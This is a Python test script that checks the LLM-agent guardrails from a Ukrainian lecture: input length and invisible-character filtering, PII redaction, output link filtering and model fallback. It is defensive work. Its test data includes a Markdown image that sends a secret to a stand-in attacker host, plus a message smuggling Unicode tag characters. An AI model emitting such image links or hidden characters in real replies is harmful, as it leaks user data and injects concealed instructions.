"""Reproduce the library behaviour lecture 6 ("Експлуатація і захист") relies on, sections 3 and 6.

Run from the repository root; needs no network and no API key:

    uv run python scripts/l6_guardrails.py

A scripted fake chat model stands in for the provider; the guardrails are the
lecture's code as printed in section 6. Each check prints PASS or FAIL with what
was observed:
  a. input guardrail: a message over 2000 characters is handed over to an
     operator and the model is never called;
  b. input guardrail: zero-width and Unicode tag characters are removed, and the
     cleaned message replaces the original (same id) instead of joining it;
  c. the built-in email, ip and credit_card detectors let a Ukrainian phone through;
  d. PIIMiddleware: built-in email detector and a custom Ukrainian phone
     detector, both with strategy="redact"; the redacted text stays in the
     conversation state as well;
  e. output guardrail: a Markdown image or a link outside our help centre
     replaces the reply with the handover message; our own link passes;
  f. ModelFallbackMiddleware: the primary model times out, the fallback answers once;
  g. ModelFallbackMiddleware: both models fail, the last model's error reaches the caller.
Redaction markers are library text and may change with a version; the versions
are printed first. Exit code 1 if any check fails.
"""

import importlib.metadata as md
import re
import sys

from langchain.agents import create_agent
from langchain.agents.middleware import (
    AgentState,
    ModelFallbackMiddleware,
    PIIMatch,
    PIIMiddleware,
    after_agent,
    before_agent,
)
from langchain_core.language_models import BaseChatModel
from langchain_core.messages import AIMessage, HumanMessage
from langchain_core.outputs import ChatGeneration, ChatResult
from langgraph.runtime import Runtime
from pydantic import Field

results: list[bool] = []

# --- The lecture's code, section 6 -------------------------------------------

MAX_MESSAGE_CHARS = 2000
INVISIBLE = re.compile("[\u200b\u200c\u200d\u2060\ufe00-\ufe0f\U000e0000-\U000e007f]")
EXTERNAL = re.compile(r"!\[[^\]]*\]\([^)]*\)|https?://(?!help\.example\.ua)\S+")
HANDOVER = "Ваше звернення передано оператору, він відповість протягом робочого дня."


@before_agent(can_jump_to=["end"])
def check_input(state: AgentState, runtime: Runtime) -> dict | None:
    """Deterministic input checks, before any model call."""
    message = state["messages"][-1]
    text = INVISIBLE.sub("", message.text)
    if len(text) > MAX_MESSAGE_CHARS:
        return {"messages": [AIMessage(HANDOVER)], "jump_to": "end"}  # the model is never called
    if text != message.text:
        return {"messages": [HumanMessage(text, id=message.id)]}  # same id: replaces the message
    return None


@after_agent
def check_output(state: AgentState, runtime: Runtime) -> dict | None:
    """No Markdown images and no links outside our help centre reach the customer."""
    reply = state["messages"][-1]
    if isinstance(reply, AIMessage) and EXTERNAL.search(reply.text):
        return {"messages": [AIMessage(HANDOVER, id=reply.id)]}
    return None


def ua_phone(text: str) -> list[PIIMatch]:
    """Ukrainian phone numbers, which the built-in detectors do not know."""
    pattern = r"\+?380[\s-]?\d{2}[\s-]?\d{3}[\s-]?\d{2}[\s-]?\d{2}"
    return [PIIMatch(type="ua_phone", value=m.group(), start=m.start(), end=m.end()) for m in re.finditer(pattern, text)]


# --- Test scaffolding --------------------------------------------------------

QUESTION = "Як скинути пароль?"
PHONE = "+380 67 123 45 67"


class ScriptedModel(BaseChatModel):
    """Returns scripted replies in order and records every prompt it received.

    A reply is a string (a plain answer) or an exception (a provider error or a
    timeout, raised as is), so one model can fail on a chosen call.
    """

    replies: list = Field(default_factory=list)
    received: list = Field(default_factory=list)

    @property
    def _llm_type(self) -> str:
        return "scripted"

    def bind_tools(self, tools, **kwargs):
        return self

    def _generate(self, messages, stop=None, run_manager=None, **kwargs):
        self.received.append(list(messages))
        if not self.replies:
            raise AssertionError("ScriptedModel has no scripted replies left")
        reply = self.replies.pop(0)
        if isinstance(reply, BaseException):
            raise reply
        return ChatResult(generations=[ChatGeneration(message=AIMessage(reply))])

    def last_prompt(self) -> str | None:
        """Text of the last message of the latest prompt: what the model was asked."""
        return self.received[-1][-1].text if self.received else None


def model(*replies) -> ScriptedModel:
    return ScriptedModel(replies=list(replies))


def run(m: ScriptedModel, text: str, middleware: list) -> dict:
    agent = create_agent(m, tools=[], middleware=middleware)
    return agent.invoke({"messages": [HumanMessage(text)]})


def check(label: str, ok: bool, observed) -> None:
    results.append(ok)
    print(f"  {'PASS' if ok else 'FAIL'}  {label}\n        observed: {observed}")


# --- Checks ------------------------------------------------------------------


def a_too_long() -> None:
    print(f"\na. Input guardrail: a message over {MAX_MESSAGE_CHARS} characters")
    m = model("should not be called")
    result = run(m, "а" * 2500, [check_input])
    last = result["messages"][-1]
    check("the reply is the handover message", last.text == HANDOVER, repr(last.text))
    check("the model is never called", m.received == [], f"{len(m.received)} model call(s)")


def b_invisible() -> None:
    print("\nb. Input guardrail: invisible characters")
    smuggled = "Як\u200b скинути\U000e0041 пароль?"
    m = model("Відповідь")
    result = run(m, smuggled, [check_input])
    print(f"        sent: {smuggled!r} ({len(smuggled)} characters, {len(QUESTION)} visible)")
    check("the model gets the cleaned text", m.last_prompt() == QUESTION, repr(m.last_prompt()))
    messages = result["messages"]
    kinds = [type(x).__name__ for x in messages]
    check(
        "the cleaned message replaces the original, not joins it",
        kinds == ["HumanMessage", "AIMessage"] and messages[0].text == QUESTION,
        f"state: {kinds}, first: {messages[0].text!r}",
    )


def c_builtin_miss_phone() -> None:
    print("\nc. Built-in detectors email, ip, credit_card and a Ukrainian phone")
    m = model("Відповідь")
    run(m, f"Мій телефон {PHONE}", [PIIMiddleware("email"), PIIMiddleware("ip"), PIIMiddleware("credit_card")])
    check("the phone reaches the model unchanged", PHONE in (m.last_prompt() or ""), repr(m.last_prompt()))


def d_pii_redact() -> None:
    print("\nd. PIIMiddleware: email (built-in) and Ukrainian phone (custom detector), strategy='redact'")
    m = model("Відповідь")
    result = run(m, f"Мій email olena@example.com, телефон {PHONE}", [
        PIIMiddleware("email", strategy="redact"),
        PIIMiddleware("ua_phone", detector=ua_phone, strategy="redact"),
    ])
    seen = m.last_prompt() or ""
    check("the email reaches the model as [REDACTED_EMAIL]", "[REDACTED_EMAIL]" in seen and "olena@" not in seen, repr(seen))
    check("the phone reaches the model as [REDACTED_UA_PHONE]", "[REDACTED_UA_PHONE]" in seen and "380" not in seen, repr(seen))
    stored = result["messages"][0].text
    check("the conversation state keeps the redacted text, not the original", stored == seen, repr(stored))


def e_output() -> None:
    print("\ne. Output guardrail: external resources in the reply")
    cases = [
        ("a Markdown image is replaced by the handover message", "Ось інструкція ![x](https://evil.example/?q=секрет)", HANDOVER),
        ("a link outside the help centre is replaced by the handover message", "Див. https://evil.example/reset", HANDOVER),
        ("a link to our help centre passes", "Див. https://help.example.ua/password-reset", None),
    ]
    for label, reply, expected in cases:
        result = run(model(reply), QUESTION, [check_output])
        messages = result["messages"]
        last = messages[-1].text
        ok = last == (expected or reply) and len(messages) == 2
        check(label, ok, f"{len(messages)} message(s), last: {last!r}")


def f_fallback() -> None:
    print("\nf. ModelFallbackMiddleware: the primary model times out")
    primary = model(TimeoutError("provider timeout"))
    backup = model("Відповідь резервної моделі")
    result = run(primary, QUESTION, [ModelFallbackMiddleware(backup)])
    last = result["messages"][-1].text
    check("the fallback model answers", last == "Відповідь резервної моделі", repr(last))
    check(
        "each model is called once",
        len(primary.received) == 1 and len(backup.received) == 1,
        f"primary: {len(primary.received)}, fallback: {len(backup.received)}",
    )


def g_fallback_exhausted() -> None:
    print("\ng. ModelFallbackMiddleware: both models fail")
    primary = model(TimeoutError("primary timeout"))
    backup = model(TimeoutError("fallback timeout"))
    try:
        run(primary, QUESTION, [ModelFallbackMiddleware(backup)])
        raised = None
    except Exception as e:  # noqa: BLE001 - the check reports whatever comes out
        raised = e
    check(
        "the last model's error reaches the caller",
        isinstance(raised, TimeoutError) and str(raised) == "fallback timeout",
        f"{type(raised).__name__}: {raised}" if raised else "no exception",
    )


def main() -> None:
    packages = ["langchain", "langchain-core", "langgraph"]
    print("Versions: " + ", ".join(f"{p} {md.version(p)}" for p in packages))
    for step in (a_too_long, b_invisible, c_builtin_miss_phone, d_pii_redact, e_output, f_fallback, g_fallback_exhausted):
        try:
            step()
        except Exception as e:  # noqa: BLE001 - one broken check must not hide the others
            check(f"{step.__name__} ran to the end", False, f"{type(e).__name__}: {e}")
    print(f"\n{sum(results)} of {len(results)} checks passed")
    sys.exit(0 if all(results) else 1)


if __name__ == "__main__":
    main()
